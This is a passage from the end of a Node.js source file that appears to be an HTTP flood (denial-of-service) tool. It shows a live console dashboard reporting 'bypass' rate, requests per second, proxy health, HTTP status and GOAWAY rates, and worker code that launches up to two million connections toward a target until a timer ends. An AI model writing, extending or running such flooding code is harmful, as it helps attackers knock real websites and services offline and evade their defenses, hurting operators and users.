      console.log(`${'Bypass:'.cyan} ${bypassRate}% ${'| RPS:'.cyan} ${total} ${'| RAM:'.cyan} ${usedMemPercent}% ${'| Proxy:'.cyan} ${proxyObjects.length - deadProxies.size}/${proxyObjects.length}`.white);
      console.log('┌──────────┬──────────┬──────────┐'.gray);
      console.log(`│ ${'Code'.padEnd(8).cyan} │ ${'Count'.padEnd(8).cyan} │ ${'%'.padEnd(8).cyan} │`);
      console.log('├──────────┼──────────┼──────────┤'.gray);
      for (let [code, count] of sortedStatuses) {
        const percentage = ((count / total) * 100).toFixed(1);
        let color = code === 'GOAWAY' ? 'magenta' : code.startsWith('2') ? 'green' : code.startsWith('4') ? 'yellow' : code.startsWith('5') ? 'red' : 'gray';
        console.log(`│ ${code.padEnd(8)} │ ${count.toString().padEnd(8)} │ ${percentage.padEnd(8)}% │`[color]);
      }
      console.log('└──────────┴──────────┴──────────┘'.gray);
      
      const goawayRate = total > 0 ? ((statuses["GOAWAY"]||0)/total*100).toFixed(1) : '0.0';
      console.log(`${'GOAWAY Rate:'.cyan} ${goawayRate}%`.magenta);
    }, 1000);
  }

  setInterval(TCP_CHANGES_SERVER, 2000);
  setTimeout(() => process.exit(1), time * 1000);

} else {
  let conns = 0;
  let i = setInterval(() => {
    if (conns < 2000000) { conns++; } else { clearInterval(i); return; }
    go();
  }, delay);

  if (debugMode) {
    setInterval(() => {
      if (statusesQ.length >= 4) statusesQ.shift();
      statusesQ.push(statuses);
      statuses = {};
      process.send(statusesQ);
    }, 250);
  }
  setTimeout(() => process.exit(1), time * 1000);
}
